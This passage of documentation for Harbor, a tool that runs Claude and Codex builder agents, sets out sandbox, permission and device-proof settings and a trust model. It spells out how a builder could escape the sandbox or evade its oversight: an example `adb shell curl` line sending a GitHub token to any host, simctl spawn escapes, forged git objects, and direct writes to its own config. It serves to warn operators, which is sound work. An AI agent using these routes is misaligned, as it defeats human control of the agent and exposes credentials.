it, GitHub answers 401, and the command says so and names this fix.
`harbor workflow checks` runs repository commands only and needs no GitHub token.
Verified on macOS with Claude Code 2.1.330 and GitHub.com; Linux, Codex and
GitHub Enterprise Server use the same code path but were not run.

**Claude builder child agents.** The delivery skill spawns planner,
implementor and reviewer children. A Claude builder does this with Claude
Code's `Agent` tool, which Harbor always enables; there is nothing to
configure. Children run inside the builder's own Claude Code process, so they
get exactly the builder's tools (`Bash`, `Read`, `Glob`, `Grep`, `Edit`,
`Write`, `Skill`, `Agent`, `TaskStop`), permission mode, and Bash sandbox
settings.
Verified on macOS with Claude Code 2.1.332 under `dontAsk` with the sandbox on
(the defaults at the time): a child created and edited files in the worktree
with `Write` and `Edit`, ran `cd sub && npm test`, and was refused a `Write`
outside the worktree. That refusal was a `dontAsk` result. Under the default
`auto` mode the classifier decides a `Write` outside the worktree, and a child,
like its builder, can write anything the operator account can.
Children also share the builder's environment, so they use the project's
GitHub token (the variable `HARBOR_GITHUB_TOKEN_ENV` names) through the same
REST helper; see **The project's GitHub token** above.

**Claude builder sandbox network.** With `[builder] sandbox = true`, Claude's
Bash commands (the REST helper, `git push`, `curl`) use a host allowlist:
`github.com`, `api.github.com`, `api.linear.app` and `registry.npmjs.org`, plus
the hosts your project configures. Harbor adds the host of `github_api_url`
(on GitHub Enterprise Server, `https://ghe.example.com/api/graphql` adds
`ghe.example.com`, which serves both the API and git), the git host of an
`api.<host>` endpoint (`api.acme.ghe.com` also adds `acme.ghe.com`), and the
host of `linear_api_url`. Only the host of an `https` URL is used; a path, port,
wildcard, user name, IP address (including numeric forms such as
`0x7f.0x0.0x0.0x1`, or any host whose last label is a decimal or `0x` number) or
whitespace is never added. A malformed GitHub value stops `harbor start` and
fails `harbor doctor` instead of widening the sandbox. A `linear_api_url` the
allowlist cannot express (for example a local `http://127.0.0.1:8080/graphql`
stub) is left out with a warning from `harbor start` and a
`Linear sandbox access: not added (...)` line in `harbor doctor`; Harbor itself
still reaches it, but builder Bash commands cannot. A GitHub.com project gets exactly the default list. `harbor doctor`
prints the list as `Builder sandbox network:` for Claude builders; it shows
what the sandbox allows, not that the host answers. A git remote on a host
other than the API host (for example SSH through a separate hostname) is not
added. A Claude builder therefore cannot use a GitHub Enterprise Server that is
addressed by an IP address or a single-label name such as `https://github/`;
Harbor refuses it instead of guessing, so give the server a DNS name. Codex
builders are unaffected, since their sandbox does not filter by host, and these
rules are applied only to Claude builders, including a retained Claude session
on a project since switched to Codex. `harbor start` and `harbor doctor` do not
check such a session, and `harbor start` does not check a Claude project whose
sandbox was off when it started and is turned on later. In both cases Harbor
checks when the sandboxed builder launches: it prints the same Linear
warning, and if the GitHub value stops it, a `Harbor: warning: the Claude
builder for <ticket> cannot run with the Bash sandbox: ...` line (once per
process); the builder stays stopped until `github_api_url` is fixed and Harbor
is restarted (or, for the second case, the sandbox is turned off again). Harbor reads the GitHub URL (`github_api_url`, or its aliases
`github_graphql_url` and `github_endpoint`) and the Linear URL
(`linear_api_url`, or `api_url`) for the sandbox once, when `harbor start`
builds its dispatcher (only the workflow package is reloaded per poll). If you
change either one, restart Harbor: a running `harbor start` keeps the old value
and, having warned once, prints nothing more. The warnings from `harbor start`
and from a resumed session say so; `harbor doctor`, which reads the current
value each run, does not. A deliberate local Linear stub needs no change. A configured DNS name is trusted as-is:
whoever can set `github_api_url` (the registry, `.harbor/pipeline.md` or
`AGENTS.md` in the main checkout) already decides where the GitHub token is
sent, so allowing that host gives them nothing new. Verified with unit tests and the production runner factory on macOS
(generated `--settings` for GitHub.com and a GitHub Enterprise Server config);
not run against a real GitHub Enterprise Server, a custom Linear endpoint, or
on Linux.

**Linked PRs.** Harbor finds a ticket's PRs from its Linear GitHub attachments,
and counts a link only when it is a PR of the project's `github_repository` on
the web host of `github_api_url`: `github.com` for the default endpoint,
`<sub>.ghe.com` for `https://api.<sub>.ghe.com/graphql`, and `<host>` (with any
port) for GitHub Enterprise Server's `https://<host>/api/graphql`. A link to any
other host is ignored, so Harbor never queries or acts on it. Nothing new to
configure.

A builder can open, attach and merge its PR and move the ticket to `Done` in
one turn. The ticket then leaves the Linear poll before Harbor has seen the
attachment. For a completed `outcome=merged` run that Harbor has not yet
verified, normal supervision re-reads that ticket's attachments from Linear, so
it can still verify the merge on GitHub and remove the worktree. This read
happens at most 3 times per run in each supervisor process, at least 60 seconds
apart. The builder's `pr_url` counts only if Linear lists it as an attachment.

### Claude builder permissions (`[builder]`)

Claude builders default to `sandbox = false` and `permission_mode = "auto"`.
These options are independent and apply to fresh and resumed Claude builders.
`auto` lets Claude Code classify additional tool calls for approval.
`dontAsk` refuses calls that would require approval. With the sandbox off, an
approved shell command has the filesystem and network access of the runner
account. The ticket worktree is a working directory, not an isolation boundary.

To restore the old defaults, set both options in
`<repo>/.harbor/workflow/workflow.toml`:

```toml
[builder]
sandbox = true
permission_mode = "dontAsk"
```

Harbor rereads these settings for every builder turn, so a change applies from
the next turn without a restart. `harbor doctor PROJECT`
reports the sandbox setting and requested permission mode. Claude Code controls
availability of `auto` for its account, model, and CLI version. Harbor's mode
setting does not change Codex or First Mate.

#### Trust model

Unless a statement in this document says it applies "with
`sandbox = true`" or "under `dontAsk`", assume the default:

- **A default Claude builder acts as the operator account.** Its Bash runs
  unsandboxed, and Claude Code's auto-mode classifier is the only check on
  what it runs. It can read and write anything that account can, including
  the main checkout, `.harbor/` (and so its own `[builder]` settings), the
  project registry (`projects.md`), Harbor's ledger directory, the builders'
  `harbor` shim (`$XDG_STATE_HOME/harbor/builder-bin/<id>/harbor`), Harbor's
  own install (its `.venv` Python and the source directory on the shim's
  `PYTHONPATH`), the `codex` and `claude` executables on Harbor's `PATH` when
  the account owns them (for example under `/opt/homebrew/bin` or
  `~/.local/bin`), and the repository's `.git` directory (`hooks/`,
  `config`). It can also reach any network host.
- **Code Owner review does not bound it.** Branch protection with Code Owner
  review on a tracked `.harbor/` covers only changes that come through a PR.
  A builder that writes `.harbor/` in the main checkout directly is not seen
  by GitHub.
- **Use `sandbox = true` where that matters**, such as a shared machine, an
  account that holds other projects' credentials, or tickets from people you
  do not trust to steer the builder. Add `permission_mode = "dontAsk"` if you
  also want calls outside Harbor's pre-approved rules refused rather than
  classified. The Bash sandbox, its host allowlist, and its read-only paths
  (the main checkout, `.harbor/`, the registry, and the repository's shared
  git `config` and `hooks/`) exist only with `sandbox = true`. Even then the
  ledger directory stays writable for operational receipts.

**`sandbox = false` with `dontAsk` is rarely useful.** Without the sandbox
there is no `autoAllowBashIfSandboxed`, so `dontAsk` refuses nearly every Bash
command: only Harbor's pre-approved prefixes (plain `harbor` and the GitHub
helper) run. Builds, tests, `git` and dev servers are refused. Use
`dontAsk` with `sandbox = true`.

### Claude builder file tools, extra hosts and `/tmp` (`[builder]`)

The host and temporary-directory settings below apply with `sandbox = true`.

**File tools.** A Claude builder has Claude Code's `Edit` and `Write` tools,
pre-approved for the ticket worktree (`Edit(//<worktree>/**)`, which covers
both). There is nothing to configure. What happens to an edit outside the
worktree depends on the permission mode:

- **Default (`auto`, sandbox off):** the rule is not a boundary. Claude's
  auto-mode classifier decides edits elsewhere, and unsandboxed Bash can write
  anything the operator's account can, including the main checkout, the ledger
  directory, the repository's `.git` directory and `.harbor/`.
- **`permission_mode = "dontAsk"`:** the rule is the tools' whole boundary.
  `dontAsk` refuses an edit or write anywhere else: no rule allows the main
  checkout, the ledger directory or the repository's `.git` directory, and a
  `Write` through a symlink in the worktree that points outside it was refused
  live. With `sandbox = true` as well, the worktree was already writable to
  sandboxed Bash, so the rule makes nothing writable that was not before. Without these tools a
builder and its children had to edit through Bash, and `dontAsk` refused some
of those commands. On HAN-94 a child implementor's
`mkdir -p tests && printf ... > tests/test_greet.py` was refused with
"Permission to use Bash has been denied because Claude Code is running in don't
ask mode", and it made no change.

**Extra hosts (`allowed_domains`).** Builds that fetch from a host outside the
[allowlist](#github-transport-github), such as `next build` downloading Google
Fonts, fail with `deny network-outbound fonts.googleapis.com:443`. Opt in per
project:

```toml
[builder]
allowed_domains = ["fonts.googleapis.com", "fonts.gstatic.com"]   # absent or [] means none
```

Each entry is one exact, lower-case host name. A scheme, port, path, wildcard
(`*.googleapis.com`), IP address, single-label name (`localhost`) or a
duplicate fails `harbor doctor` and stops `harbor start` instead of being
widened or dropped. Subdomains are not included: list each host. **What it
widens:** every Bash command in the builder and its children can send data to
those hosts and download from them. Code the builder runs (tests, build
scripts, dependencies) can do so too, so a host that serves user content or
accepts uploads is a way to exfiltrate the worktree, the GitHub token's reach
aside. `harbor doctor` prints the merged list as `Builder sandbox network:` and
names the extra hosts on the next line.

**Shared `/tmp` (`allow_tmp`).** Claude Code points `TMPDIR` at its own
writable directory (`/tmp/claude-<uid>` on macOS), so code that asks for a temp
directory (`tempfile`, `os.tmpdir()`, `mktemp`) already works. A test that
hardcodes `/tmp` does not: `sqlite3.connect('/tmp/x.db')` fails with `unable to
open database file`. If you can, make the test use the temp directory. If not,
opt in:

```toml
[builder]
allow_tmp = true   # absent or false means off
```

This adds `/tmp` (and `/private/tmp`, its real path on macOS) to the Bash
sandbox's writable paths. **What it widens:** `/tmp` is shared by every
process and user on the host. A builder can then read and overwrite files
other programs keep there, leave files that persist after the run and that
later builders or other tools may trust, and replace a file another program is
about to open. The operator checkout and the registry stay read-only to
sandboxed Bash (the ledger directory is writable for receipts, as without
`allow_tmp`).
Network and Unix-socket rules are unchanged, so writing a socket file in `/tmp`
does not let the builder connect to it. A per-run `TMPDIR` would not have fixed
the hardcoded-`/tmp` case, which is why this is a separate opt-in. `harbor
doctor` prints `Builder sandbox writes: [builder] allow_tmp adds ...` when it
is on.

Both settings apply to Claude builders only and are read per launch, like the
rest of the workflow. Codex builders are not changed: their sandbox does not
filter hosts, and Codex's `workspace-write` sandbox already lets it write
`/tmp` by default. A PR that changes `.harbor/` needs a
human merge (see below), since it could grant these. Everything else in the
sandbox stays as it was: `failIfUnavailable`, no unsandboxed commands, no
excluded commands, and the `device_proof` rules. With the sandbox off (the
default) neither setting has any effect, and `harbor doctor` reports them as
inactive.

Verified on macOS with Claude Code 2.1.332 by running Harbor's exact builder
argv at the time (`sonnet`, low effort, `dontAsk` with the sandbox on) against a throwaway repository and linked
worktree. With neither opt-in, `fonts.googleapis.com`, `fonts.gstatic.com` and
`example.com` were denied by the sandbox, and the `/tmp` database failed. With
both, the fonts hosts answered (HTTP 400/404/200), the `/tmp` database was
created, and `example.com` was still denied. In every run, `Write` outside the
worktree, Bash `echo x > <outside>` and `Write` through a symlink in the
worktree were refused; those refusals came from `dontAsk` and the sandbox,
and a default `auto` builder with the sandbox off is not held to them. Not run
on Linux.

One limit of Claude Code itself remains: in `dontAsk` mode, a Bash command
with a `?` in a URL argument (`curl 'https://example.com/?a=1'`) is refused as
a permission, whatever the host. The same request made from a script, such as
Python's `urllib`, is only checked by the network allowlist.

Another: in `dontAsk` mode Claude Code refuses every Bash command that sets an
environment variable: `FOO=1 cmd`, `env FOO=1 cmd`, `/usr/bin/env FOO=1 cmd`,
`cd sub && FOO=1 npm test`, `export FOO=1` (alone or chained),
`set -a; . ./.env.local`, `sh -c 'FOO=1 cmd'`, and even
`node -e "console.log('FOO=' + x)"`. Only an exact allow rule passes one, which
is why Harbor's two commands have one. `Bash(export:*)` does not help, and
`Bash(env:*)` would approve every command behind `env`, so Harbor adds neither.
In `dontAsk` mode, each turn's shell note tells the builder to write variables
to an env file in the worktree with `Write` (`.env.local`, which Next.js, Vite
and dotenv read, or `node --env-file=.env.local script.js`) and never to commit
it. In the default `auto` mode no shell note is sent; the classifier decides
such commands, and of that note only the GitHub helper line is sent.
The web-proof note names `.env.local` itself, so it does not depend on the
shell note. With web proof, the builder starts a dev server with Bash `run_in_background: true` and
stops it with `TaskStop`. `cmd &` and `nohup` leave a process that outlives the
session, and a later `pkill` or `lsof` cannot see it. A `claude -p` session
whose background command is still running does not end until that command
exits; live, that took 614 s without `TaskStop` and 31 s with it. Verified on
macOS with Claude Code 2.1.332.

### Device and browser proof (`[builder]`)

A project's own rules often require screenshots from an Android emulator, an
iOS Simulator or a local web server. With the Bash sandbox enabled and no
device-proof grants, access to all three can fail. With the sandbox off,
`device_proof` still controls Harbor's preparation and instructions.

| Tool | Failure inside the sandbox |
| --- | --- |
| `adb start-server`, `adb devices` | `could not install *smartsocket* listener: Operation not permitted` (the adb server cannot bind 127.0.0.1:5037) |
| `xcrun simctl list`, `simctl io booted screenshot` | `CoreSimulatorService connection became invalid` (the XPC lookup is denied) |
| `python3 -m http.server`, Metro, Expo, `next dev` | `PermissionError: [Errno 1] Operation not permitted` on `bind` |

To allow them, list the platforms in your workflow copy:

```toml
[builder]
device_proof = ["android", "ios", "web"]   # any subset; absent or [] means off
```

Each platform adds one Claude Code sandbox rule:

| Platform | Adds | What it is for |
| --- | --- | --- |
| `android` | `network.allowLocalBinding = true` | the `adb` client reaches the adb server on `127.0.0.1:5037` (and can start it) |
| `web` | `network.allowLocalBinding = true` | dev servers (`http.server`, Metro, Expo, Next) bind a local port, and clients such as `curl` fetch it |
| `ios` | `network.allowMachLookup = ["com.apple.CoreSimulator.CoreSimulatorService", "com.apple.CoreSimulator.SimLaunchHost-arm64"]` (`-x86` on an Intel Mac) | `xcrun simctl list`, `install`, `launch` and `io booted screenshot` on a booted simulator |

The iOS names were found live, not guessed. A sandboxed Claude builder had
every other CoreSimulator service denied. With `CoreSimulatorService` alone,
the booted simulator showed `liblaunch_sim.dylib could not be opened`, and
`simctl install booted` said `No devices are booted`. Adding the host's
`SimLaunchHost` made install, launch and screenshot work. `simdiskimaged`,
`SimulatorTrampoline`, `SimRenderingServices.*` and
`SimAudioProcessorServices.*` were not needed, so they are not granted. Only
the arm64 name was verified, on an Apple silicon Mac.

**Harbor boots the devices, not the builder.** The sandbox cannot be
narrowed enough to boot devices:
- An emulator registers Mach services (`bootstrap_check_in`).
- Booting a simulator needs more CoreSimulator access than the rules above.

So before each launch of a builder with `android` or `ios`, Harbor, running
outside the sandbox, makes sure one device per platform is up:
- **Android:** an attached device is used as is. Otherwise Harbor starts the
  adb server and boots the first AVD by name with
  `emulator -avd <name> -no-snapshot-save`, then waits up to 4 minutes for
  `sys.boot_completed`. The emulator keeps running afterwards.
- **iOS:** a booted simulator is used as is. Otherwise Harbor runs
  `xcrun simctl boot` and `bootstatus -b` on the first available iPhone of
  the newest iOS runtime.

Harbor prints the result to its log and appends it to the builder's prompt.
When a boot fails, the prompt quotes the literal error and tells the builder
to report it as a blocker instead of working around it. To use a
particular device, boot it yourself before Harbor launches the builder.

**Web screenshots with Playwright.** With `web`, a builder can serve the app on
127.0.0.1 and screenshot it with Playwright. With `sandbox = true` this works
inside the sandbox with no extra rule, but Chromium must run with
`--single-process`:

```js
const browser = await chromium.launch({ args: ["--single-process"] });
const page = await browser.newPage({ viewport: { width: 1440, height: 900 } });
await page.goto("http://127.0.0.1:3000/");
await page.screenshot({ path: "desktop.png" });
await page.setViewportSize({ width: 390, height: 844 });
await page.screenshot({ path: "mobile.png" });
```

Inside the sandbox, a normal launch dies with
`bootstrap_check_in org.chromium.Chromium.MachPortRendezvousServer.<pid>: Permission denied (1100)`.
Chromium registers a Mach service for its child processes, and the sandbox
allows looking services up but not registering them. In single-process mode,
use one page and resize it: a second browser context crashed the browser.
Harbor puts these instructions in the builder's prompt when `web` is enabled,
with or without the sandbox. Only the sandboxed case was verified.

**What you are trusting the builder with.** With the sandbox enabled, each
platform gives approved commands a path outside that boundary. The sandbox flags stay set
(`failIfUnavailable`, `allowUnsandboxedCommands = false`), and the host
allowlist and writable paths do not change. Even so, a builder with these
rules can reach hosts and files the sandbox would otherwise block:

- **`android`.** adb talks to a device that runs outside the sandbox.
  `adb shell curl https://any-host/?t=$GITHUB_TOKEN` reaches any host, with
  anything the builder can read in the request. `adb push` and `adb pull` move
  worktree files on and off the device.
- **`ios`.** CoreSimulatorService runs outside the sandbox and acts for the
  builder. `xcrun simctl openurl booted https://any-host/...` reaches any host.
  A probe with only `CoreSimulatorService` allowed ran `simctl openurl`
  successfully. `xcrun simctl spawn` of a binary the
  builder compiled for the simulator runs code outside the sandbox, with
  access to the host filesystem. Treat `ios` as a sandbox escape. It can also
  install, erase or delete any simulator of the user running Harbor.
- **`web` (and `android`, which uses the same rule).** `allowLocalBinding`
  lets every Bash command connect to any local port, not only the dev server.
  That includes:
  - the adb server;
  - Chrome remote-debugging ports;
  - a Docker TCP socket, which is host root;
  - databases and other local APIs.

  It also lets the builder listen on `0.0.0.0`, so a server it starts can be
  reachable from your network.

These paths matter only with `sandbox = true`. With the default (sandbox
off) Harbor adds none of these rules, because a default builder already acts
as the operator account (see [Trust model](#trust-model)):
its Bash reaches any host, every local port and the host filesystem without
them, and `device_proof` only makes Harbor boot devices and add prompt notes.

**Who should enable it.** With `sandbox = true`, enable a platform only when
both are true:
- the machine running Harbor holds nothing the builder must not reach, such
  as other projects' credentials, a Docker daemon or browsers with debugging
  ports open;
- you would accept the builder acting as your user: with its network access
  and, with `ios`, with its file access.

The same two conditions apply to running a default (unsandboxed) Claude
builder at all, with or without `device_proof`. A dedicated machine or user
account for Harbor is the safe setup. On a shared workstation, on a machine
with production credentials, or for repositories whose tickets come from
people you do not trust to steer the builder, use `sandbox = true` and do not
enable these platforms.

**No repository control bounds a device-proof builder.** With
`sandbox = true`, treat enabling `ios` or `android` as letting the builder act
as the user who runs Harbor. These are additional paths out of the sandbox; a
default builder (sandbox off) already acts as that user without them:
- **`ios`.** `simctl spawn` runs builder-compiled code outside the sandbox with
  that user's file access. It can rewrite any file the user can, including
  the main checkout's `.harbor/workflow/workflow.toml`, which widens the grant
  for every later launch. GitHub branch protection never sees that change.
- **`android`.** adb gives a path out of the sandbox to the network and to
  files moved on and off the device.

So no Harbor check and no GitHub setting bounds a sandboxed builder with
these platforms, or a default builder with or without them. Only enable them
where that is acceptable (see "Who should enable it").

**Changes that come through a PR.** A builder could also open a PR that grants
itself different `[builder]` settings, or widens which builders get those
settings through `[quota_fallback]`. Harbor's own checks (below) are best effort: the builder
holds a GitHub token and can write its worktree's git directory (with the
default, the whole repository `.git`), so it can get around any check that
runs on the builder's machine. What GitHub can enforce
depends on whether the project tracks `.harbor/`:
- **`.harbor/` untracked** (Harbor reads it from the main checkout). CODEOWNERS
  and branch protection on `/.harbor/` do not apply, because no PR touches
  `.harbor/`. The main checkout, `.harbor/` included, and the project
  registry can be written by anything that runs as the operator account:
  - the builder's own Bash, which is unsandboxed by default
    (`sandbox = false`); only the auto-mode classifier stands in the way;
  - the project's `install_command`, which runs unsandboxed in every new
    worktree. A low-risk PR that only adds a `postinstall` to `package.json`
    can edit `<repo_path>/.harbor/workflow/workflow.toml`, auto-merge, and
    widen the grant on the next worktree. With `[builder] pre_turn_install =
    true` it also runs before a builder turn when the dependency inputs
    changed (see
    [Dependency installs](#dependency-installs-before-each-turn-install_command)).
    On macOS that reinstall, like the creation-time install, runs in Harbor's
    install sandbox, which cannot write the main checkout, `.harbor/` or git
    metadata. On Linux it is refused;
  - git hooks (#59);
  - the `ios` and `android` escapes above (with `sandbox = true`).
- **`.harbor/` tracked.** GitHub branch protection with required Code Owner
  review on `/.harbor/` makes a PR that touches `.harbor/` need a human
  approval. A change that lands in `.harbor/` through rename detection, from a
  PR whose diff touches only other paths, may not trigger Code Owner review.
  This has not been verified on GitHub. This is the recommended setup for a project that enables
  `device_proof`. It covers only changes that come through a PR. It does not
  stop the direct writes listed above, including a default builder's own
  unsandboxed Bash writing the main checkout's `.harbor/`, and it does not
  bound the device escapes.

To set it up for a tracked `.harbor/`:

1. Add `.github/CODEOWNERS` on the base branch with a line that gives `.harbor/`
   to a person or team, never to the account whose token the builder uses:

   ```text
   /.harbor/ @your-org/harbor-admins
   ```

2. In the repository's Settings → Branches (or Rules → Rulesets), add a rule for
   the base branch that:
   - requires a pull request before merging, with at least 1 approval;
   - requires review from Code Owners;
   - dismisses stale approvals when new commits are pushed;
   - blocks force pushes and deletion.
3. Do not add the builder's account or token to the bypass list. The rule must
   also apply to administrators if that account is an admin; turn on "Do not
   allow bypassing the above settings", or leave the account out of a
   ruleset's bypass list.
4. Check it: open a test PR that edits `.harbor/` and confirm GitHub shows
   "Review required" from the code owner.

**What Harbor checks on its own commands (best effort).** These checks stop
the builder merging a `.harbor/` change by accident through Harbor's own
commands. They do not stop a builder that means to get around them.
- **What counts:** any change to a path under `.harbor/`, compared after
  Unicode NFC normalisation and case folding, so `.HARBOR/` and
  `.harbor/workflow/WORKFLOW.toml`, which land on the real files on macOS, count
  too. Two comparisons, and either one counts:
  - `.harbor/` on the PR's base against what merging the PR would land there,
    from `git merge-tree --write-tree`. That is the same ort merge GitHub runs,
    over every merge base. On a git without `--write-tree`, the PR head is
    compared with every merge base.
  - every commit in the PR (`base..head`), as a conservative extra. For a
    merge commit, only the content it introduces itself counts.

  A merge conflict counts as unreadable. Neither comparison models a rebase
  merge: rebase replays commits with rename detection, which can land an edit
  to another path in `.harbor/`. So `pr-merge --method rebase` is refused with
  "human merge required: rebase merges can't be checked for .harbor/ changes"
  whenever anything under `.harbor/` is tracked at the base, the head or the
  merge result. Projects that keep `.harbor/` untracked may still rebase.
  `pr-merge` defaults to `--method squash`, which lands the merge result the
  check reads.
- **An untracked `.harbor/`.** Harbor reads the workflow from the main
  checkout, so a project may keep `.harbor/` untracked. When neither the merge
  base nor the PR head tracks anything under `.harbor/`, the PR cannot change
  it and the check passes. A PR that starts tracking `.harbor/` content counts
  as a change.
- **SHAs:** both come from GitHub as full SHAs, never from a local
  `origin/<base>` ref, which a builder can forge with `git tag` or
  `git update-ref`.
- **The repository's git config is not read.**
  - The check runs in a throwaway bare repository that borrows only the object
    directory of the main repository's git dir. When Harbor runs `pre_merge`
    itself, it resolves that git dir from the project's `repo_path`, not from
    the worktree's `.git` file.
  - The throwaway repository runs no hooks and no fsmonitor, and does not use
    ssh or `ext::` transports, upload-pack hooks, replacement objects, grafts,
    commit-graphs or a shallow file.
  - A commit missing locally is fetched only from Harbor's own URL for the
    configured repository, with `--upload-pack=git-upload-pack`, into the
    throwaway repository. The URL's host comes from the configured API URL:
    - `api.github.com` becomes `github.com`;
    - `api.<name>.ghe.com` becomes `<name>.ghe.com`;
    - any other host is GitHub Enterprise Server, which serves git on its API
      host, and is used unchanged (for example `https://api.corp.example/api/graphql`
      fetches from `api.corp.example`, never `corp.example`).
  - The fetch authenticates with Harbor's GitHub token: the same
    `GITHUB_TOKEN`, `GH_TOKEN` or `github_token_env` variable the REST helper
    uses. Harbor passes it to git through environment config, as an
    `http.https://<host>/.extraheader` scoped to that host. It never appears
    on the command line, and errors are redacted.
  - With no token, a missing commit fails closed with "no GitHub token is
    configured".
  - **Run inside the builder** (`pr-merge`, or `harbor workflow check` started
    by the builder), the check uses the builder's own environment and
    executables. Its result is only as trustworthy as the builder.
- **Unreadable is refused too.** These count as unreadable:
  - missing commits, or a SHA that does not match the PR head;
  - any tracked entry whose path case-folds to `.harbor` or anything below it
    that is not a plain directory (040000) or a regular file (100644 or
    100755), at the base, the head or the merge result. That covers symlinks
    and submodules at any depth and in any letter case, such as
    `.HARBOR -> cfg`, `.harbor/WORKFLOW -> ../cfg` or
    `.harbor/workflow/config.toml -> ../../cfg.toml`. On macOS, Harbor's
    runtime would follow those links to files outside `.harbor/`.
- **Where it runs:**
  - `pre_merge` in the bundled readiness hook and in `harbor workflow check`;
  - the builder's merge command, the GitHub helper's `pr-merge N --sha SHA`.
- **The helper's `api` command is an allowlist.**
  - Reads (`GET`, `HEAD`) go through when they carry no request body, except
    on `/graphql`: GraphQL is POST only, so its mutation allowlist always
    applies.
  - Writes are allowed only for PR create, PR edit, issue and review comments,
    replies, reviews and labels, under `/repos/<owner>/<repo>/` for the
    configured repository. A PR edit (`PATCH pulls/N`) may set only `title`
    and `body`; `base`, `state` and every other field are refused.
  - GraphQL mutations are allowed only for `addPullRequestReviewThreadReply`,
    `resolveReviewThread`, `unresolveReviewThread` and `addComment`. The query
    is parsed: escapes are decoded, comments stripped and aliases resolved to
    the real field. Fragments inside a mutation, batches and anything Harbor
    cannot parse are refused.
  - A review may only `COMMENT` or `REQUEST_CHANGES`; `APPROVE` is refused.
  - REST writes are limited to the repository Harbor configured
    (`HARBOR_GITHUB_REPOSITORY`). The helper's own commands use that
    repository, a different `--repo` is refused, and with none configured
    the helper refuses to run. GraphQL calls name their target by node ID,
    so this limit does not apply to them; reads go through for any
    repository.
  - Merges, refs, contents and branch protection are refused there.

**Known ways around Harbor's checks.** For a tracked `.harbor/`, branch
protection with Code Owner review stops the first four when the PR touches
`.harbor/` itself (see the rename caveat above). None of them is stopped for an
untracked `.harbor/`:
- the GitHub token used directly, for example `curl` to the REST or GraphQL API;
- the GitHub MCP server's merge tool when `[github] transport = "mcp"`;
- `git push` to the base branch;
- the builder's own Bash, which by default (`sandbox = false`) runs
  unsandboxed as the operator account, with only the auto-mode classifier in
  the way. It can write the main checkout, an untracked or tracked `.harbor/`
  and the project registry directly, so branch protection never sees the
  change;
- the repository's git directory, which the builder can write (with
  `sandbox = true`, only the parts a commit and push need; with the default,
  all of it, including `hooks/` and `config`). Harbor reads
  its objects but no config, refs or hooks. git does not verify that a loose
  object's content matches its name when it reads it, so the builder could
  write content under an existing commit's or tree's ID that hides a
  `.harbor/` change from the check;
- the builder's own environment: `PATH`, `PYTHONPATH`, `HARBOR_GIT_DIR` and
  `HOME`. Wherever the check runs inside the builder, the builder chooses
  which `git` and which Harbor code run, and which git dir they read;
- anything Harbor runs outside the sandbox that a merged PR controls (the
  `install_command`, git hooks), or that the builder's own worktree controls
  (with `[builder] pre_turn_install = true`, the `install_command` before a
  turn, which on macOS runs in Harbor's install sandbox and on Linux is
  refused), and, with `sandbox = true`, the `ios` and `android` escapes.
  These can edit the main checkout directly, so branch protection does not
  stop them either;

**Fail-closed config.** An unknown platform (`"andriod"`), a repeated
platform, a value that is not a list of strings, or another key in `[builder]`
makes the workflow invalid. `harbor start` refuses the project, and
`harbor doctor` exits 2 with the reason. Absent or empty, Harbor boots
nothing, and with `sandbox = true` the generated `--settings` are byte-for-byte
what they were before this option existed. With the sandbox off the settings
carry `"sandbox": {"enabled": false}` whatever `device_proof` says.

**Doctor.** `harbor doctor` uses the same decision as the builder launcher.
It reports the grant whenever any Claude builder of the project could run with
it:
- `builder_provider: claude`;
- either side of a `[quota_fallback]` builder pair;
- a retained Claude builder session in the ledger, which resumes on Claude
  even after the project switches to Codex.

With `sandbox = true` it prints
`Device proof: <platforms> · applies to Claude builders (<why>)` and one
`grants ...` line per rule; with Claude possible and nothing configured, it
prints `Device proof: off (builder sandbox has no local ports ...)`. With the
sandbox off (the default) no rule is granted, so it prints
`Device proof: <platforms> · runner preparation only (Bash sandbox is off) · applies to Claude builders (<why>)`
with no `grants` lines, or `Device proof: off (no device preparation configured)`
when nothing is configured. The section is read with the
rest of the workflow on every builder launch, so an edit applies on the next
turn.

**Linux.** Claude Code's settings documentation describes `allowLocalBinding`
and `allowMachLookup` as macOS-only, and there is no iOS Simulator on Linux.
With `sandbox = true` on a non-macOS host, `harbor doctor` adds
`not effective on this host: ...`, and `harbor start` prints the same warning
once. With the sandbox off neither warns, since no sandbox rule is added. Harbor has not been tested
with this option on Linux.

**Codex builders.** `device_proof` does not change a Codex builder. Harbor
already runs Codex with `workspace-write` and network access. Under that
sandbox, `adb start-server`, `adb devices` and a `127.0.0.1` HTTP server plus
`curl` worked without any change. Codex has no setting for Mach services, so
`xcrun simctl` fails there (`CoreSimulatorService connection became invalid`)
and cannot be enabled. When `[builder]` is set and a Codex builder could run,
`harbor doctor` prints `Device proof: not applied to Codex builders (...)`
and `harbor start` warns once.

**Proof scope.** Verified on an Apple silicon Mac with Claude Code 2.1.332 and
Codex CLI 0.170.0. Live haiku builder sessions used Harbor's exact builder
argv at the time (`dontAsk`, sandbox on). `codex sandbox` used an equivalent
permission profile. A sandboxed builder ran `adb -s emulator-5554 exec-out screencap -p` (a 1080 x 2400 PNG)
and `simctl io booted screenshot` (1206 x 2622). It also ran Playwright
(`playwright-core` 1.58, headless Chromium 145) with `--single-process` against a
page on 127.0.0.1, at 1440 x 900 and 390 x 844. Harbor's device check reused
the running emulator and simulator. Not verified:
- Linux;
- an Intel Mac (the `SimLaunchHost-x86` name);
- Harbor cold-booting an emulator or simulator (both were already running).

### Editing mid-run

Editing `.harbor/workflow/` while a ticket is in flight never blocks it. The
next builder launch reloads the copy and renders its prompt from it, so the new
models and policy (including `merge_mode`) reach the builder, and Harbor records a `policy_change` receipt. There is no
`reconcile` step.

## Dependency installs before each turn (`install_command`)

`install_command` in `pipeline.md` is the project's dependency install, for
example `pnpm install` or `uv sync`. By default Harbor runs it once, outside
the builder sandbox and unsandboxed, when it creates a worktree.

The pre-turn reinstall is opt-in per project, in
`<repo>/.harbor/workflow/workflow.toml`:

```toml
[builder]
pre_turn_install = true   # absent or false: off; any other value fails closed
```

**Who needs it.** A builder that cannot install for itself:

- a Claude builder with `[builder] sandbox = true`. Claude Code's sandbox
  cannot write `.gitmodules`, `.idea/` and similar files deep in
  `node_modules` (see below);
- a Codex builder. Its `workspace-write` sandbox cannot write the npm cache in
  `~/.npm`, so `npm install` fails with `EPERM` there.

A Claude builder with the Bash sandbox off (the default since #69) can run its
own installs and does not need it.

With the opt-in, Harbor runs the command in two places, and on macOS both run
in Harbor's own install sandbox:

1. **When it creates a worktree** (`WorktreeManager.install`), on the base
   branch's files. Harbor then records the worktree's dependency inputs.
2. **Before each builder turn**, Claude and Codex alike (`harbor.dependencies`),
   when the turn needs it. This happens only after the launch is authorized.
   Every dispatcher launch carries an authorization that re-checks scope and,
   for a resume, that the run is still current. Harbor checks it before the
